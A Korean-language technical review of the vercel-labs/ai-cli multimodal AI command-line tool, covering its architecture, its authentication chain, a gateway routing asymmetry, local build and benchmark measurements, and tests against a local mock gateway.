---
name: 2026-12-06-vercel-ai-cli
description: "원문 글: vercel-labs/ai-cli, 멀티모달 생성과 타입드 결정 및 MCP를 묶은 AI CLI. 텍스트, 이미지, 영상, 음성 생성과 타입드 판단을 터미널 명령으로 호출하는 Vercel Labs의 멀티모달 AI CLI입니다."
metadata:
  type: "article"
  title: "vercel-labs/ai-cli, 멀티모달 생성과 타입드 결정 및 MCP를 묶은 AI CLI"
  date: "2026-12-06"
  repo: "vercel-labs/ai-cli"
  tags: ["터미널", "LLM 게이트웨이", "MCP", "에이전트 스킬", "TypeScript"]
  reading_minutes: 19
  byline: "github.com/vercel-labs/ai-cli 읽는 데 19분 v0.9.2, commit fcdf85b (2026-12-06)"
  human_page: "../../site/2026-12-06-vercel-ai-cli.html"
---

# vercel-labs/ai-cli, 멀티모달 생성과 타입드 결정 및 MCP를 묶은 AI CLI

텍스트, 이미지, 영상, 음성 생성과 타입드 판단을 터미널 명령으로 호출하는 Vercel Labs의 멀티모달 AI CLI입니다.

## 요약

ai-cli는 대화형 챗봇이 아니라 셸 파이프라인과 코딩 에이전트가 호출하는 도구입니다. Vercel AI Gateway로 생성한 결과를 파일, JSON, 종료 코드로 돌려주고 `ai decide` 판단과 내장 MCP 서버 `ai mcp`도 제공합니다.

**판정: Vercel AI Gateway 환경과 에이전트 연동에 맞춰 선택합니다** Vercel AI Gateway 계정으로 이미지, 영상, 음성 파이프라인이나 `ai decide` 확률 분기를 셸과 CI에 붙이거나, Claude Code와 Codex 같은 코딩 에이전트에 `ai mcp`로 미디어 생성 도구를 연결할 때 적합합니다. 반대로 Ollama 로컬 모델, BYOK 직접 API 키, 텍스트 스트리밍과 대화 이력이 필요하면 `llm`, `mods`, `aichat`이 맞습니다.

### vercel-labs/ai-cli가 요청을 처리하는 네 갈래 흐름

1. **단일 번들 진입과 3단계 인증**: 222.5 kB `dist/index.js`가 61 ms 만에 기동하며 `AI_GATEWAY_API_KEY`, `0600 auth.json`, `@vercel/oidc` 순서로 인증합니다.
2. **커스텀 Gateway 경로: decide, image, video, models**: `mediaSettings()`가 `--base-url`, `--scope`, `--headers`와 `seed=0` 패치를 적용해 Vercel AI Gateway v4 전용 경로로 호출합니다.
3. **싱글턴 고정 경로: text와 audio 비대칭**: 기본 `gateway()` 싱글턴을 그대로 써서 `AI_GATEWAY_BASE_URL`을 무시하고 비스트리밍 `generateText` 버퍼링으로 동작합니다.
4. **출력과 프리뷰 및 내장 MCP 서버 ai mcp**: TTY에는 파일과 Kitty 및 OpenH264 WASM 프리뷰를, Pipe에는 원시 바이너리를 보내며 `ai mcp`는 분리된 자식 프로세스로 8개 도구를 노출합니다.

### 의존성 4개로 구성된 멀티모달 파이프 CLI와 공개 카탈로그 482모델

v0.9.2 커밋 `fcdf85b` 기준 스타 959개인 `vercel-labs/ai-cli`는 대화형 챗봇이나 코드 수정 에이전트가 아닙니다. 대화 이력과 스트리밍을 제외하고 텍스트, 이미지, 영상, 음성 생성과 `ai decide` 확률 판단을 예측 가능한 파일, JSON, 종료 코드 0/1/2로 실행합니다.

런타임 의존성은 `ai`, `@ai-sdk/gateway`, 지연 로드되는 `sharp`, `undici` 4개뿐입니다. CLI 파서, MP4 파서, Kitty 프리뷰, MCP 2026-07-28 서버를 모두 자체 구현했습니다. API 키 없이 빈 설정 폴더에서 `ai models`를 실행하자 공개 엔드포인트에서 56개 제작사의 482개 모델과 실시간 프로바이더 지연, TPS, 가동률을 바로 받아 왔습니다.

*[그림] API 키 없이 조회한 Vercel AI Gateway 482개 모델 공개 카탈로그와 claude-opus-4.6, --type evaluation 실행 캡처입니다.*

*[그림] 단일 번들과 3단계 인증 체인, mediaSettings()와 싱글턴 gateway()의 라우팅 비대칭 구조도입니다.*

`packages/ai-cli/package.json`에는 `Apache-2.0`이 적혀 있지만 저장소 안에 실제 `LICENSE` 파일이 없어 GitHub API가 `license: null`을 반환합니다.

### Apple M4 Pro 빌드, 399개 테스트 통과, 44 MB 격리 설치, 61 ms 기동

Node v24.16.0 기반 Apple M4 Pro에서 `ai-cli` 단일 빌드는 222.5 kB `index.js`와 387.6 kB `openh264.wasm` 생성에 0.22초가 걸렸고, `tsc-ts` 타입 검사는 0.87초 오류 0건, `oxlint`는 14 ms 오류 0건 및 경고 25건, `vitest`는 28개 파일 399개 테스트를 10.13초 만에 모두 통과했습니다.

198.2 kB `npm pack` 타르볼을 빈 폴더에 `npm install --omit=dev`로 설치하자 0.82초 만에 18개 패키지 44 MB가 깔렸으며 취약점은 0건이었습니다. libvips를 포함한 19 MB 터미널 프리뷰용 `sharp`가 용량의 43%를 차지하지만 동적 `import()`라 기동 시 로드되지 않아, 콜드 스타트 중앙값은 60.7~62.1 ms, Max RSS는 75.8 MiB로 59.9 ms인 `codex --version`과 비슷했습니다.

*[그림] M4 Pro 로컬 빌드, 타입 검사, 399/399 테스트 통과 기록과 격리 설치 44 MB 분해 캡처입니다.*

*[그림] 44 MB 디스크 구성, claude와 codex 및 ai-cli 콜드 스타트 비교, 공개 카탈로그 482개 모델 분포 차트입니다.*

- 482 모델: 56개 제작사를 포함한 무인증 공개 카탈로그
- 61.4 ms: Max RSS 75.8 MiB 기준 `ai --help` 기동 중앙값
- 44 MB: 취약점 0건, sharp 비중 43%인 18패키지 격리 설치
- 399/399 통과: 10.13초 만에 마친 Vitest 28개 테스트 파일

영상 프리뷰는 `ffmpeg` 설치 없이 378 KiB `openh264.wasm`과 자체 MP4 파서로 중간 키프레임을 추출해 Kitty 그래픽스로 출력합니다.

### 로컬 Mock Gateway 검증: 와이어 페이로드, 멀티모달 파이프, 라우팅 비대칭

바이너리를 수정하지 않고 `127.0.0.1` 로컬 HTTP Mock Gateway를 띄워 실제 요청을 추적했습니다. `ai login`은 `/v1/credits`가 401을 반환하면 파일을 만들지 않고, 200 응답 시 `0700` 디렉터리와 `0600` 권한 `auth.json`을 원자적으로 기록했습니다. `ai decide`는 `POST /v4/ai/decision-model`에 `ai-decision-model-specification-version: 4`, `ai-model-id`, `x-vercel-ai-gateway-team`, `http-referer`, `x-title` 헤더를 담아 보내며 1차 503 응답을 자동 재시도해 통과했습니다.

`ai image "a glass dragon" -q | ai video "animate wings"` 파이프는 비-TTY 환경에서 68바이트 원시 PNG를 곧바로 넘겨 `video-model/start`와 2회 상태 폴링을 거쳐 `.webm` 파일을 저장했습니다. `--seed 0` 패치와 멀티모델 부분 실패 종료 코드 `2`도 정상 동작했으나, `AI_GATEWAY_BASE_URL`을 지정한 `ai text`는 로컬 서버 요청 0건인 채 실제 프로덕션 게이트웨이에 접속해 실패하면서 코드의 라우팅 비대칭이 확인됐습니다.

*[그림] 로컬 Mock Gateway가 수신한 ai decide 와이어 헤더, JSON 본문, 503 자동 재시도 캡처입니다.*

*[그림] ai image | ai video 원시 파이프, seed=0 패치, 부분 실패 exit 2, ai text baseURL 비대칭 검증 화면입니다.*

공백이 포함된 모델 ID, 깨진 JSON stdin, 일반 파일을 가리키는 `AI_CLI_OUTPUT_DIR`, `exit 1`을 내는 503 카탈로그 실패 등 예외 상황 5종도 모두 차단됐습니다.

### 내장 MCP 서버 `ai mcp` 보안 경계와 대표 AI CLI 5종 비교

`ai mcp`는 외부 MCP SDK 없이 4 MiB 프레임 디코더와 최대 8개 동시 실행 레지스트리를 구현해 `server/discover`와 `ttlMs: 3600000`을 쓰는 최신 MCP `2026-07-28`과 `initialize` 기반 레거시 `2025-11-25`를 함께 지원합니다. `extraArgs`에 `--base-url`, `--scope`, `--headers`를 넣는 에이전트 호출을 차단해 서버 환경변수의 `AI_GATEWAY_API_KEY` 유출을 막습니다.

`llm`은 SQLite 이력과 임베딩 및 로컬 모델에, `mods`는 스트리밍 텍스트 필터에, `aichat`은 Rust REPL과 RAG에, `claude -p`와 `codex exec`는 자율 코드 편집에 유리합니다. `ai-cli`는 코딩 에이전트에 `ai mcp`로 연결해 멀티모달 생성과 `decide` 확률 분기를 맡기는 보완 도구로 적합합니다.

*[그림] ai mcp의 2026-07-28 server/discover, --base-url 주입 차단, 144.9 ms decide 도구 실행 캡처입니다.*

*[그림] vercel-labs/ai-cli와 llm, mods, aichat, claude -p, codex exec의 7개 항목 비교 매트릭스입니다.*

유료 개인 API 키가 필요한 실제 클라우드 모델 응답 품질, Kitty 터미널 육안 렌더링, Vercel OIDC 자동 인증 경로는 실행하지 않았습니다.

### Apple M4 Pro 직접 빌드와 로컬 Mock Gateway 실측 요약

**좋았던 점**

- 가벼운 런타임: 총 18패키지 취약점 0건인 직접 의존성 4개, 0.22초 빌드, 61 ms대 기동 속도, 399/399 테스트 통과를 확인했습니다.
- 멀티모달 파이핑과 타입드 결정: `image | video` 원시 바이너리 파이프, 0/1/2 종료 코드, `ai decide` 확률 JSON과 503 자동 재시도가 안정적입니다.
- 보안 경계를 갖춘 내장 MCP: 외부 의존성 없는 동시성 stdio로 MCP `2026-07-28`과 `2025-11-25`를 함께 지원하며 `extraArgs`의 `--base-url` 탈취 시도를 차단합니다.
- 무인증 공개 모델 카탈로그: API 키 없이 482개 모델의 가격과 프로바이더별 실시간 지연, TPS, 가동률을 바로 조회합니다.

**아쉬웠던 점**

- Vercel AI Gateway 종속: OpenAI나 Anthropic 직접 키(BYOK)와 Ollama 같은 로컬 모델, OpenAI 호환 서버는 연결할 수 없습니다.
- `text`와 `audio`의 라우팅 비대칭 및 비스트리밍: `decide`, `image`, `video`와 달리 `AI_GATEWAY_BASE_URL`을 무시하고 `generateText` 버퍼링 방식이라 스트리밍이 없습니다.
- 대화 이력 및 REPL 부재와 실험 단계: 상태 없는 단발 실행만 지원하며 프리-1.0인 `v0.9.2` 버전이라 플래그 변경 이력이 잦습니다.
- 저장소 `LICENSE` 파일 누락: `package.json`에는 `Apache-2.0`이 적혀 있으나 실제 `LICENSE` 파일이 없어 GitHub API가 `license: null`을 반환합니다.

### 활용 시나리오

- **Claude Code나 Codex 같은 코딩 에이전트에 이미지, 영상, 음성, 분류 도구를 붙일 때** [직접 확인]: `ai mcp --profile all`의 2026-07-28 및 2025-11-25 이중 프로토콜과 `--base-url` 보안 차단, 144.9 ms `decide` 도구 실행을 확인했습니다.
- **셸이나 CI 파이프라인에서 Boolean, Choice, Score 확률 분기나 멀티모델 이미지 비교를 실행할 때** [직접 확인]: 로컬 Mock Gateway로 `ai decide | jq` 출력, 503 재시도, `image | video` 파이프, 부분 실패 종료 코드 `2`를 검증했습니다.
- **API 키 없이 멀티 프로바이더 모델 가격, 실시간 지연, TPS를 조회할 때** [직접 확인]: `ai models`와 `ai models <id>` 명령으로 482개 모델과 프로바이더별 실시간 지연, TPS, 가동률을 무인증으로 확인했습니다.
- **로컬 Ollama 추론, BYOK 직접 과금, 실시간 스트리밍 터미널 요약이 필요할 때** [일부 확인]: `ai-cli`는 Gateway v4 전용이고 `text` 스트리밍이 없으므로 `llm`, `mods`, `aichat`을 선택하는 편이 맞습니다.

### 설치 전 확인 사항

- [중간] `ai text`와 `ai audio`는 싱글턴 `gateway()`를 써서 `AI_GATEWAY_BASE_URL`을 무시하고 프로덕션 `ai-gateway.vercel.sh`로만 접속합니다. 사내 프록시나 커스텀 게이트웨이 환경에서는 `decide`, `image`, `video`, `models`와 다르게 동작합니다.
- [낮음] `packages/ai-cli/package.json`에는 `Apache-2.0`이 선언돼 있지만 저장소 안에 `LICENSE` 파일이 없어 GitHub API가 `license: null`을 반환합니다. `ai video start -o operation.json`의 `providerMetadata`에는 웹훅 서명 비밀값이 포함될 수 있으므로 비공개로 관리해야 합니다.
- [낮음] 모든 생성과 판단 입력은 Vercel AI Gateway를 거쳐 외부 업스트림 프로바이더로 전송됩니다. `ai login` 키는 `0600` 권한 `~/.config/ai-cli/auth.json`에 평문 JSON으로 저장되며 `AI_GATEWAY_API_KEY` 환경변수가 우선합니다.

### 시작 명령

Node.js 22 이상이 필요하며 `npm install --omit=dev` 기준 18패키지 44 MB가 설치됩니다. `ai models`는 무인증으로 실행되고 생성과 결정에는 Vercel AI Gateway API 키가 필요합니다.

```
npm install -g ai-cli
ai models claude-opus-4.6          # API 키 없이 공개 카탈로그 조회
ai login                           # ~/.config/ai-cli/auth.json (0600)
ai image "a dragon" | ai video "animate this" -o ./clips/
ai decide --boolean "refund=Refund requested?" < ticket.txt
ai mcp --profile all               # MCP 2026-07-28 + 2025-11-25 stdio 서버
```

## 세 줄 요약

- **핵심 기능:** Vercel AI SDK 7인 `ai@7.0.139`와 Vercel AI Gateway인 `@ai-sdk/gateway@4.0.112` 위에 구축한 멀티모달 생성 및 판단 CLI입니다. 텍스트, 이미지, 영상, 음성 생성과 `ai decide` 타입드 확률 판단, 2026-07-28 및 2025-11-25 규격을 지원하는 `ai mcp` 내장 MCP 서버를 222.5 kB 번들 하나와 378 KiB `openh264.wasm`에 담았습니다. 대화 이력이나 텍스트 스트리밍 대신 결과를 파일, JSON, 종료 코드 0/1/2로 반환합니다.
- **실측 결과:** 격리 설치는 0.82초 만에 18패키지 취약점 0건으로 완료됐고 콜드 스타트 중앙값은 60.7~62.1 ms였습니다. API 키 없이 공개 카탈로그 482개 모델을 바로 조회했고, 로컬 Mock Gateway로 `ai image | ai video` 파이핑과 `ai mcp`의 `--base-url` 탈취 차단을 확인했습니다. 반면 `ai text`와 `ai audio`는 싱글턴 `gateway()`를 호출해 `AI_GATEWAY_BASE_URL`을 무시하고 스트리밍도 지원하지 않는 비대칭이 확인됐습니다.
- **적합한 환경:** 이미 Vercel AI Gateway를 쓰거나 Claude Code, Codex 같은 코딩 에이전트에 이미지, 영상, 음성, 분류 도구를 한 번에 연결할 때 적합합니다. OpenAI나 Anthropic 직접 키(BYOK), Ollama 로컬 모델, 대화 이력과 스트리밍이 필요하면 `llm`, `mods`, `aichat`이 맞습니다. `package.json`에는 `Apache-2.0`이 적혀 있으나 저장소 루트에 `LICENSE` 파일이 빠져 있는 점도 도입 전에 확인해야 합니다.

## 1. 대화형 챗봇 대신 파이프라인과 MCP에 집중한 구조

터미널용 AI CLI 도구는 이미 다양합니다. Simon Willison의 `llm`은 SQLite 로그와 플러그인 생태계를 갖췄고, Charm의 `mods`는 Unix 텍스트 필터에 특화돼 있으며, Rust 기반 `aichat`은 REPL과 RAG, 로컬 모델을 한 바이너리에 담았습니다. 여기에 `claude -p`와 `codex exec` 같은 코딩 에이전트 CLI도 쓰입니다. v0.9.2 커밋 `fcdf85b` 기준 스타 959개, 포크 81개, 오픈 이슈 15개인 `vercel-labs/ai-cli`는 이 도구들과 목적이 다릅니다.

`ai-cli`는 터미널 챗봇이나 코드 수정 에이전트가 아닙니다. **대화 이력, REPL, 텍스트 스트리밍을 모두 두지 않았습니다.** 대신 셸 파이프라인과 코딩 에이전트가 텍스트, 이미지, 영상, 음성 생성과 Boolean, Choice, Score 타입드 판단을 **예측 가능한 파일, JSON, 종료 코드 0/1/2**로 호출하도록 설계했습니다. 멀티모달 생성 및 결정용 Unix 파이프 도구이자 코딩 에이전트용 MCP 서버입니다.

개인 API 키를 넣지 않고 빈 `XDG_CONFIG_HOME`에서 `ai models`를 먼저 실행하자 바로 응답이 돌아왔습니다. Vercel AI Gateway의 `GET /v1/models`와 `/endpoints`가 공개 엔드포인트라 로그인 없이도 56개 제작사의 **482개 모델** 가격, 컨텍스트 크기, 프로바이더별 p50 지연, TPS, 가동률을 실시간으로 조회합니다.

*[그림] 그림 1. API 키 없이 ai models claude-opus-4.6과 ai models --type evaluation을 실행한 화면입니다. 56개 제작사 482개 모델과 프로바이더별 실시간 지연, TPS, 가동률을 바로 조회합니다.*

## 2. 의존성 4개, 자체 파서, Gateway 라우팅 비대칭

저장소 `repos/vercel-ai-cli`는 Turborepo 모노레포이며 테스트 포함 16,421줄 TypeScript 파일 70개로 이루어진 CLI 본체 `packages/ai-cli`, Next.js 기반 공식 문서 사이트 `apps/web`, 에이전트 스킬 문서 `skills/ai-cli/SKILL.md`로 나뉩니다. CLI 패키지의 `package.json`에 선언된 **런타임 의존성은 4개뿐**입니다.

- `ai@7.0.139`: `generateText`, `generateImage`, `experimental_generateVideo`, `generateSpeech`, `transcribe`, `experimental_decide`를 제공하는 Vercel AI SDK 7 코어
- `@ai-sdk/gateway@4.0.112`: 하위 의존성으로 `@vercel/oidc`를 포함하는 Vercel AI Gateway v4 프로바이더
- `sharp@0.35.5`: WebP, SVG, JPEG 이미지를 Kitty 터미널 프리뷰용 PNG로 변환할 때만 동적 `import("sharp")`로 지연 로드
- `undici@7.30.2`: PR #136에서 고정한 AI SDK 영상 URL 다운로드 전송 계층 보안 패치 버전

`commander`, `yargs`, `chalk`, `@modelcontextprotocol/sdk`도 쓰지 않습니다. 692줄 CLI 옵션 파서 `src/lib/command.ts`, ANSI 색상과 진행 표시인 `shimmer.ts` 및 `progress.ts`, 560줄 MP4 박스 파서 `mp4.ts`, PNG 인코더 `png.ts`, Kitty 그래픽스 프로토콜 `kitty.ts`, 합산 917줄인 MCP 2026-07-28 동시성 stdio 서버 `mcp-protocol.ts`와 `mcp-transport.ts`까지 모두 직접 작성했습니다. 빌드 스크립트 `scripts/build.mjs`는 `esbuild`로 `src/index.ts`를 222.5 kB `dist/index.js` 단일 파일로 묶고, Emscripten으로 컴파일한 Cisco OpenH264인 387.6 kB `openh264.wasm`만 옆에 복사합니다.

*[그림] 그림 2. vercel-labs/ai-cli의 내부 모듈 구성과 3단계 인증 체인, mediaSettings() 경로와 싱글턴 gateway() 경로가 갈리는 라우팅 비대칭 구조입니다.*

### 2.1 3단계 인증 체인과 원자적 `auth.json` 권한 설정

`src/lib/auth.ts`와 `@ai-sdk/gateway/dist/index.js`에 구현된 인증 우선순위는 세 단계입니다.

1. **`AI_GATEWAY_API_KEY` 환경변수:** 최우선으로 적용되며 `ai-gateway-auth-method: api-key` 헤더로 전송됩니다.
2. **`XDG_CONFIG_HOME`을 지원하는 `~/.config/ai-cli/auth.json`:** `ai login`이 브라우저를 열거나 stdin으로 키를 받아 `GET /v1/credits`로 먼저 유효성을 검증한 뒤 저장합니다. `auth.ts:58-76`의 `writePrivateFile()`은 `open(tempPath, "wx", 0o600)`, umask 방어용 파일 디스크립터 `chmod(0o600)`, `fsync()`, `rename()` 순서로 원자적으로 기록하며 PR #133부터 상위 디렉터리 권한도 `0o700`으로 제한합니다. `src/index.ts:10`에서 `login`, `logout`, `mcp`를 제외한 모든 명령 실행 전에 `applyStoredKey()`가 이 키를 환경변수에 적재합니다.
3. **`@vercel/oidc` 폴백:** `AI_GATEWAY_API_KEY`와 `auth.json`이 모두 없으면 `@ai-sdk/gateway` 내부 `getGatewayAuthToken()`이 `getVercelOidcToken()`을 호출해 `authMethod: "oidc"`로 인증을 시도합니다. Vercel 배포 환경이나 OIDC 토큰이 주입된 CI에서 별도 키 없이 연결하는 경로입니다.

### 2.2 코드에서 확인한 Gateway 라우팅 비대칭과 `seed=0` 패치

커맨드 소스를 전수 확인하면서 문서만으로는 알기 어려운 내부 동작 두 가지를 찾았습니다.

> **주의: 발견 1: `text` 및 `audio`와 `decide`, `image`, `video`, `models` 사이의 Gateway 라우팅 비대칭**
>
> `decide`, `image`, `video`, `models`는 모두 `src/lib/media-options.ts`의 `mediaSettings()`를 거쳐 `createGateway({ baseURL, teamIdOrSlug, headers })` 인스턴스를 새로 생성합니다. 따라서 `--base-url`, `AI_GATEWAY_BASE_URL`, `--scope`, `--headers` 옵션이 일관되게 반영됩니다. 반면 `src/commands/text.ts`와 `src/commands/audio.ts`는 `ai` 및 `@ai-sdk/gateway`의 **기본 싱글턴 `gateway`**를 그대로 호출하고 `fetchGatewayModels()`도 옵션 없이 부릅니다. 이 싱글턴은 `baseURL`이 `https://ai-gateway.vercel.sh/v4/ai`로 고정돼 있어 사내 프록시나 로컬 Mock Gateway로 바꿀 수 없습니다. `text.ts`는 `streamText` 대신 `generateText`를 쓰기 때문에 응답이 끝날 때까지 중간 토큰도 출력되지 않습니다.

두 번째는 `src/lib/media-options.ts:193-209`에 들어간 커스텀 `fetch` 패치입니다. Gateway 4.0.101이 진릿값 검사로 0 시드를 누락한다는 주석과 함께, `--seed 0`을 전달했을 때 SDK의 `if (seed)` 검사가 `0`을 버리지 않도록 `/image-model`과 `/video-model(/start)` 요청 본문을 가로채 `seed: 0`을 다시 넣습니다. `src/commands/image.ts`는 모델 카탈로그의 `tags: ["image-generation"]`을 확인해 Gemini 이미지 모델이나 Quiver Arrow 2 SVG 모델은 `generateText` 경로로 보내고, GPT Image나 Flux 같은 전용 이미지 모델은 `generateImage` 경로로 분기합니다. 카탈로그 조회가 실패하면 임의로 API를 추측하지 않고 명시적 `--api` 지정을 안내하며 종료합니다.

*[그림] 그림 3. ai-cli의 9개 서브커맨드 전체 구성표입니다. TTY와 Pipe 출력 방식, 기본 타임아웃, --base-url 지원 비대칭, MCP 프로파일 매핑을 정리했습니다.*

### 2.3 `ffmpeg` 없이 동작하는 터미널 영상, 이미지, 음성 프리뷰

`ai-cli`의 `src/lib/kitty.ts`는 `TERM=xterm-kitty`와 `kitty`, `ghostty`, `wezterm`, `warpterminal` 등의 `TERM_PROGRAM`, `LC_TERMINAL=iterm2`를 감지해 PNG를 4,096바이트 단위 Kitty Graphics 이스케이프 시퀀스인 `\x1b_Ga=T,f=100,...`로 stderr에 출력합니다. PNG가 아닌 WebP나 SVG가 들어올 때만 `sharp`를 동적 임포트해 PNG로 변환하며 SVG는 긴 변 512px와 흰 배경 `flatten`을 적용합니다.

영상 프리뷰는 외부 `ffmpeg` 설치를 요구하지 않습니다. 자체 MP4 파서 `src/lib/mp4.ts`로 영상 중간 지점의 H.264 IDR 키프레임(SPS/PPS/슬라이스)을 추출한 뒤, 번들에 포함된 `src/lib/h264-wasm.ts` 기반 378 KiB `openh264.wasm`으로 YUV 프레임을 디코딩하고 자체 PNG 인코더 `png.ts`를 거쳐 터미널에 출력합니다. `audio speak`는 대화형 TTY에서 WAV를 직접 디코딩하거나 로컬의 `afconvert`, `ffmpeg`를 호출해 파형을 그리고 오디오를 바로 재생하며 `--no-play`, `--no-waveform` 옵션으로 끌 수 있습니다.

## 3. Apple M4 Pro 로컬 빌드, 테스트, 격리 설치 성능 실측

24 GB 메모리, macOS 27.2.1, Node v24.16.0, npm 11.17.0 사양 Apple M4 Pro에서 빌드, 테스트, 격리 설치, 콜드 스타트, 메모리 점유량을 차례로 측정했습니다.

```
git clone https://github.com/vercel-labs/ai-cli.git repos/vercel-ai-cli
cd repos/vercel-ai-cli
npm ci
npm run build --workspace ai-cli
npm run typecheck --workspace ai-cli   # tsc-ts --noEmit (TypeScript 7 Go 컴파일러)
npm run lint --workspace ai-cli        # oxlint src/
npm test --workspace ai-cli            # vitest run
```

`apps/web`까지 포함한 모노레포 전체 `npm ci`는 956개 패키지 설치에 13.09초가 걸렸으며, 이때 출력된 취약점 17개는 `apps/web`과 개발 의존성 항목입니다. `esbuild` 기반 `ai-cli` 단일 빌드는 **0.22초**, TypeScript 7 기반 `tsc-ts` 타입 검사는 **0.87초 오류 0건**, 70개 파일 96개 규칙을 검사한 `oxlint`는 Emscripten 생성 파일인 `openh264.mjs` 경고를 포함해 **14 ms 오류 0건 및 경고 25건**이었습니다. `vitest run`은 **28개 테스트 파일, 399개 테스트를 10.13초 만에 모두 통과**했습니다.

실제 사용자가 `npm install -g ai-cli`를 실행했을 때 설치되는 런타임 크기를 재기 위해 `packages/ai-cli`에서 `npm pack`으로 배포 타르볼을 만든 뒤 빈 격리 폴더에 `npm install --omit=dev`로 설치했습니다.

*[그림] 그림 4. 좌측은 Apple M4 Pro에서 진행한 빌드, 타입 검사, 린트, 399개 테스트 통과 기록이고 우측은 npm pack과 격리 런타임 설치 크기 분해 결과입니다.*

| 측정 항목 | 실측값 (Apple M4 Pro, Node 24.16) | 세부 내역 |
| --- | --- | --- |
| npm 배포 타르볼 `npm pack` | **198.2 kB**, 압축 해제 시 641.7 kB | 파일 4개: `dist/index.js` 222.5 kB, `dist/openh264.wasm` 387.6 kB, `README.md` 30.3 kB, `package.json` 1.4 kB |
| 격리 설치 `npm install --omit=dev` | **0.82초**, 18패키지, **취약점 0건** | `node_modules` 총 **44 MB**: `@img/sharp-libvips`와 `sharp` 19 MB(43%), `ai` 9.5 MB, `zod` 8.1 MB, `@ai-sdk/*` 4.3 MB, `undici` 2.1 MB, `ai-cli` 636 KB |
| 10회 반복 콜드 스타트 중앙값 | **60.7~62.1 ms**, 최초 1회 449.3 ms | `--version` 60.7 ms, `--help` 61.4 ms, `image --help` 61.0 ms, `decide --help` 61.6 ms, `video --help` 62.1 ms |
| 동일 장비 타 CLI `--version` 8회 비교 | `claude` 9.9 ms, `codex` 59.9 ms, `ai` 61.1 ms | 네이티브 바이너리 `claude`보다는 느리나 Rust 기반 `codex`와 비슷한 기동 시간 |
| 메모리 `/usr/bin/time -l` | `--help` Max RSS **75.8 MiB**, 피크 38.6 MiB | 공개 API 호출을 포함한 `ai models --json` 1.22초, Max RSS **129.5 MiB**, 피크 86.6 MiB |

`ai-cli` 자체 코드는 636 KB이고 전체 패키지 수도 18개뿐이지만, 17 MB `@img/sharp-libvips-darwin-arm64`를 포함한 터미널 이미지 프리뷰용 `sharp`가 설치 용량의 **43%인 19 MB**를 차지합니다. 대신 시작 시점에 `sharp`를 정적으로 불러오지 않고 프리뷰 실행 시점에만 동적 `import("sharp")`로 로드하므로 `--help`나 `decide` 기동 시간은 **61 ms대**로 유지됩니다.

*[그림] 그림 5. Apple M4 Pro 실측 종합 차트입니다. A는 44 MB 런타임 디스크 분해, B는 claude, codex, ai-cli 콜드 스타트 비교, C는 API 키 없이 조회한 공개 카탈로그 482개 모델 분포입니다.*

## 4. 로컬 Mock Gateway로 확인한 파이핑, 페이로드, MCP, 예외 처리

유료 계정이 필요한 실제 클라우드 모델 과금 호출은 실행하지 않고, `ai-cli` 바이너리를 수정하지 않은 상태에서 Node.js로 **Vercel AI Gateway v4 프로토콜을 응답하는 로컬 HTTP 서버 `127.0.0.1`**을 띄웠습니다. 격리 설치한 `ai` 바이너리를 `AI_GATEWAY_BASE_URL`과 `--base-url`로 연결해 9개 시나리오의 실제 HTTP 요청, 헤더, 본문, 파이프, 종료 코드를 확인했습니다.

### 4.1 `ai login` 및 `logout`과 `ai decide` 와이어 프로토콜, 503 자동 재시도

`ai login --no-browser`에 잘못된 키를 파이프로 전달하자 로컬 서버의 `GET /v1/credits`에서 401을 받고 종료 코드 `1`과 함께 아무것도 저장되지 않았다는 문구를 출력하며 파일을 생성하지 않았습니다. 유효한 테스트 키를 전달하자 `XDG_CONFIG_HOME/ai-cli` 디렉터리를 `0700`, `auth.json`을 `0600` 권한으로 원자적 저장했고 `ai logout` 직후 파일이 삭제됐습니다.

이어서 `ai decide`에 JSON 티켓을 stdin으로 넘기고 `--boolean`, `--choice`, `--score` 3개 질문을 함께 지정하면서 첫 요청만 `HTTP 503`을 반환하도록 설정했습니다. 로컬 서버가 수신한 요청 경로는 `POST /v4/ai/decision-model`이었고, 첫 503 응답 뒤 SDK가 자동으로 2회차 재시도를 보내 정상 JSON 출력과 종료 코드 `0`으로 완료됐습니다. 수신된 와이어 헤더에는 `ai-decision-model-specification-version: 4`, `ai-gateway-protocol-version: 0.0.1`, `ai-gateway-auth-method: api-key`, `ai-model-id: typesafe-ai/jev`, `x-vercel-ai-gateway-team: team-fieldbook`과 모든 요청에 공통 부착되는 `http-referer: https://github.com/vercel-labs/ai-cli`, `x-title: ai-cli`가 들어 있었습니다. Vercel AI Gateway v4는 OpenAI 호환 `/v1/chat/completions` 대신 **전용 경로와 전용 헤더 규약**을 사용합니다.

*[그림] 그림 6. 로컬 Mock Gateway에 실제 ai decide를 실행해 2회차에 성공한 503 자동 재시도와 POST /v4/ai/decision-model 와이어 헤더 및 JSON 요청 본문을 캡처한 화면입니다.*

추가로 응답 스키마 검증 동작도 확인했습니다. `ai mcp`에서 `decide` 질문을 1개만 보냈을 때 Mock 서버가 `refund`, `team`, `tone` 3개 키를 돌려주자 AI SDK의 `experimental_decide`가 요청하지 않은 키가 섞인 응답을 프로바이더 오류로 판정해 부분 JSON을 내보내지 않고 실패 처리했습니다. 요청 질문 ID와 응답 키를 일치시키자 정상 통과했습니다.

### 4.2 멀티모달 Unix 파이프 `image | video`, `seed=0` 패치, 종료 코드, `text` 비대칭

`ai-cli`의 대표 파이프라인인 `ai image "a glass dragon" -q | ai video "animate wings"`를 실행했습니다. `ai image`는 stdout이 TTY가 아닌 것을 감지하자 파일 저장 대신 헤더가 `89504e47`인 **68바이트 원시 PNG 바이트**를 stdout으로 보냈고, `ai video`가 이를 stdin에서 읽어 `POST /v4/ai/video-model/start` 본문의 `mediaType: "image/png"` `image` 필드로 전달한 뒤 `/video-model/status`를 `pending → completed` 상태로 2회 폴링해 `vid_done_001.webm`을 저장했습니다. 비동기 분리 명령인 `ai video start -o op.json`, `pending` 상태와 종료 코드 0을 반환한 `ai video status op.json`, `completed` 상태에서 완료 파일을 내려받는 `ai video status op.json --download -o ./clips/` 순서도 정상 동작했습니다.

소스에서 확인한 `--seed 0` 패치와 종료 코드 규칙, `ai text`의 `baseURL` 비대칭도 그대로 재현됐습니다.

- **`--seed 0 --n 2 --max-images-per-call 1`:** `POST /v4/ai/image-model` 2회 호출 모두 와이어 JSON 본문에 `seed: 0`이 포함됐습니다.
- **멀티모델 부분 실패 종료 코드:** `-m "openai/gpt-image-2,test/fail-model"`에서 1개 성공과 1개 실패가 나자 성공한 PNG를 남긴 채 **종료 코드 `2`**를 반환했고, 실패 모델만 지정하자 **종료 코드 `1`**을 반환했습니다.
